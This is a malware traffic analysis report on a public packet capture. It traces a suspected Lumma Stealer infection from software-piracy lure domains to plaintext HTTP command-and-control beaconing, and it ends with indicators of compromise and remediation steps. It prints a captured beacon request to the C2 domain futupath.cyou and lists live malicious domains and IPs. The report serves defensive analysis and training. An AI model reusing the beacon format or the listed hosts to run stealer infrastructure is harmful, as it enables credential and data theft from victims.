# Network Traffic Analysis: Suspected Lumma Stealer Infection Chain

## 1. Scope
- **Source**: Public sample capture (2026-08-10-traffic.pcap) — sourced from 
  malware-traffic-analysis.net, a public repository of archived malware 
  traffic samples used for training and research
- **Analyst**: Peter Victory Obioha
- **Tool**: Wireshark
- **Objective**: Analyze a captured pcap to identify indicators of a 
  malware infection chain, from initial delivery through command-and-control 
  (C2) communication

## 2. Methodology
1. Reviewed DNS query traffic to identify suspicious domain lookups
2. Investigated TLS handshake (SNI) data to confirm which domains the host 
   actually connected to
3. Filtered for HTTP POST requests to identify potential data exfiltration 
   or C2 beaconing
4. Used Follow HTTP Stream to reconstruct full request/response content
5. Compiled indicators of compromise (IOCs) and mapped the infection timeline

## 3. Timeline & Findings

### 3.1 Initial Lure — Suspicious Domain Resolution
At the start of the capture, the host (172.16.1.101) queried several 
domains with names strongly suggesting a software piracy/cracking lure — 
a common Lumma Stealer distribution method (fake "cracked" software or 
keygen downloads):

| Time | Domain | Resolved IPs |
|------|--------|---------------|
| 0.000s | freeprosoftzs.info | 172.67.142.13, 104.21.63.10 |
| 1.31s | newlycrack.com | 104.21.79.112, 172.67.170.136 |
| 3.04s | rupatch.com | 104.21.36.241, 172.67.201.52 |

These domain names (freeprosoftzs, newlycrack, rupatch) are consistent 
with cracked-software lure sites commonly used to distribute infostealer 
malware.

### 3.2 Confirmed Connection — TLS Client Hello
While the domain resolved to two IPs, only one was actually used. A TLS 
Client Hello packet confirmed the live connection:

Frame 8 | 172.16.1.101 → 172.67.142.13:443
TLSv1.2 Client Hello (SNI=freeprosoftzs.info)


This confirms the host initiated an HTTPS connection to the lure domain. 
As the session was encrypted, the specific file delivered could not be 
directly observed, but the connection timing and domain naming strongly 
suggest this was the initial payload delivery stage.

### 3.3 Command-and-Control Beaconing
Approximately 6 minutes after the initial connection, the host began 
sending repeated HTTP POST requests in plaintext to a second suspicious 
domain:

Host: futupath.cyou
Destination IP: 64.89.161.173
Protocol: HTTP (port 80, unencrypted)
Pattern: 13 POST requests over ~35 seconds


**Sample request:**

POST / HTTP/1.1
Host: futupath.cyou
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
(KHTML, like Gecko) Chrome/109.0.5414.120 Safari/537.36

uid=da25142f289f063412bb829d1866556b9ba195a08d19&cid=


**Server response:**

HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/octet-stream
Content-Length: 39057


**Analysis**: The infected host transmits a unique victim identifier 
(`uid`) and a campaign identifier (`cid`) to the C2 server — a pattern 
consistent with stealer malware tracking infected machines by build or 
distribution campaign. The server responds with a 39KB binary payload, 
indicating either post-infection module delivery or a bidirectional data 
channel. The repeated, evenly-spaced request pattern is consistent with 
automated malware beaconing rather than legitimate user-driven traffic.

## 4. Indicators of Compromise (IOCs)

| Type | Value | Role |
|------|-------|------|
| Domain | freeprosoftzs.info | Initial lure / suspected payload delivery |
| Domain | newlycrack.com | Related lure domain (queried, connection not confirmed) |
| Domain | rupatch.com | Related lure domain (queried, connection not confirmed) |
| Domain | futupath.cyou | Command-and-control (C2) server |
| IP | 172.67.142.13 | Lure site (Cloudflare-fronted) |
| IP | 64.89.161.173 | C2 server |
| HTTP Parameter | uid=da25142f289f063412bb829d1866556b9ba195a08d19 | Victim/bot identifier |
| User-Agent | Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.5414.120 Safari/537.36 | Associated with C2 traffic |

## 5. Suspected Infection Chain

1. **Lure**: User visits or is redirected to a fake "free software" site 
   (freeprosoftzs.info)
2. **Delivery**: Encrypted download over HTTPS (content not visible, but 
   connection confirmed via TLS SNI)
3. **Execution**: Malware runs on the host
4. **C2 Beaconing**: ~6 minutes later, host begins periodic check-ins to 
   futupath.cyou with a unique victim ID, receiving binary responses from 
   the server

## 6. Remediation Recommendations
- Block identified domains and IPs at the network perimeter (firewall/DNS 
  sinkhole)
- Treat any host observed communicating with these IOCs as compromised — 
  isolate and reimage rather than attempting in-place remediation
- Implement DNS filtering/monitoring to flag lookups to newly-registered 
  or suspicious-TLD domains (e.g. .cyou, .info) combined with 
  software-piracy-themed naming
- Deploy egress filtering to detect and alert on plaintext HTTP POST 
  requests containing suspicious parameter patterns (e.g. long hex-string 
  identifiers)
- User security awareness training on the risks of downloading cracked 
  software or unofficial application installers
- Consider TLS inspection at the network boundary where feasible, to gain 
  visibility into encrypted delivery-stage traffic

## 7. Conclusion
This traffic capture shows a complete, plausible infostealer infection 
chain — from an initial software-piracy lure through to structured C2 
beaconing with victim identification. While the initial payload delivery 
could not be directly inspected due to encryption, the domain naming, 
connection timing, and subsequent C2 behavior are highly consistent with 
Lumma Stealer or a similar credential/data-stealing malware family.
